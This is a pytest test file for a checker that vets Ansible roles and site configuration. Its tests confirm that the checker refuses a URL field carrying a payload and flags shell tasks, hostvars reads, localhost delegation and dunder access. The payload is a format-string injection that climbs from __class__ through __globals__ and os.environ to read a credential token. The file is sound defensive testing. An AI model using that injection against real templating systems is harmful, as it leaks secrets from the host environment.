"""The role-surface check (`fundament_model.rolesurface`): a role's text cannot read another
host, shell out or let a site value reach a second template language; a site value of the wrong
shape is refused at load."""

from __future__ import annotations

import shutil
from pathlib import Path

import pytest
import yaml

from fundament_model import ModelError, load_site
from fundament_model.rolespecs import collect
from fundament_model.rolesurface import surface_problems

ROOT = Path(__file__).resolve().parents[2]
SITES = ROOT / "tests" / "model" / "fixtures" / "sites"
PAYLOAD = ("https://example.org/uv/{version}/uv-{triple}.tar.gz?e="
           "{version.__class__.__mro__[2].__init_subclass__.__globals__[sys]"
           ".modules[os].environ[FAKE_OPERATOR_TOKEN]}")


def test_a_site_value_that_is_a_template_payload_is_refused_at_load(tmp_path):
    site = tmp_path / "example"
    shutil.copytree(SITES / "example", site)
    profiles = site / "catalogue" / "profiles.yml"
    data = yaml.safe_load(profiles.read_text())
    data["classes"].setdefault("managed", {}).setdefault("params", {})[
        "fundament.linux.host_kit.host_kit_uv_mirror"] = PAYLOAD
    profiles.write_text(yaml.safe_dump(data))
    with pytest.raises(ModelError, match="host_kit_uv_mirror: .* is not a url"):
        load_site(site)


def test_the_product_passes_the_check():
    collect(ROOT / "collections")  # raises on a problem, and on an exception that matches nothing


@pytest.mark.parametrize(("tasks", "rule"), [
    ("- ansible.builtin.find: {paths: [/x]}\n  delegate_to: localhost\n", "delegate"),
    ("- ansible.builtin.debug: {msg: '{{ hostvars[\"h\"].x }}'}\n", "hostvars"),
    ("- ansible.builtin.shell: echo hi\n", "shell"),
    ("- name: n\n  when: x.__class__\n  ansible.builtin.debug: {msg: hi}\n", "dunder"),
])
def test_each_task_rule(tmp_path, tasks, rule):
    root = tmp_path / "root"
    role = root / "ansible_collections" / "ns" / "coll" / "roles" / "r"
    (role / "tasks").mkdir(parents=True)
    (role / "tasks" / "main.yml").write_text(tasks)
    problems = surface_problems(root, role, "ns.coll.r")
    assert any(f": {rule}: " in p for p in problems), problems


def test_a_template_read_as_apt_text_names_the_computed_dest(tmp_path):
    role = tmp_path / "r"
    (role / "tasks").mkdir(parents=True)
    (role / "templates").mkdir()
    (role / "tasks" / "main.yml").write_text(
        "- name: Write\n  ansible.builtin.template:\n    src: x.j2\n    dest: \"{{ where }}\"\n")
    (role / "templates" / "x.j2").write_text("{{ value | to_json }}\n")
    problem = next(p for p in surface_problems(tmp_path, role, "a.b.r") if "apt-insecure" in p)
    assert "computed `dest`" in problem and "this template's own task" in problem


def test_a_dot_directory_under_roles_is_no_role(tmp_path):
    spec = "argument_specs:\n  main:\n    options: {}\n"
    play = "- hosts: all\n  tasks: []\n"

    def tree(name: str) -> Path:
        coll = tmp_path / name / "ansible_collections" / "ns" / "coll"
        (coll / "roles" / "r" / "meta").mkdir(parents=True)
        (coll / "roles" / "r" / "meta" / "argument_specs.yml").write_text(spec)
        (coll / "playbooks").mkdir()
        (coll / "playbooks" / "p.yml").write_text(play)
        return coll

    tree("plain")
    coll = tree("hidden")
    (coll / "roles" / ".hidden" / "meta").mkdir(parents=True)
    (coll / "roles" / ".hidden" / "meta" / "argument_specs.yml").write_text(spec)
    (coll / ".hidden" / "roles" / "r" / "meta").mkdir(parents=True)
    (coll / ".hidden" / "roles" / "r" / "meta" / "argument_specs.yml").write_text(spec)
    (coll / ".hidden" / "playbooks").mkdir()
    (coll / ".hidden" / "playbooks" / "q.yml").write_text("- hosts: all\n  tasks: [{shell: x}]\n")
    found = collect(tmp_path / "hidden", skip_vendored=False)
    assert found == collect(tmp_path / "plain", skip_vendored=False)
    assert list(found) == ["ns.coll.r"]
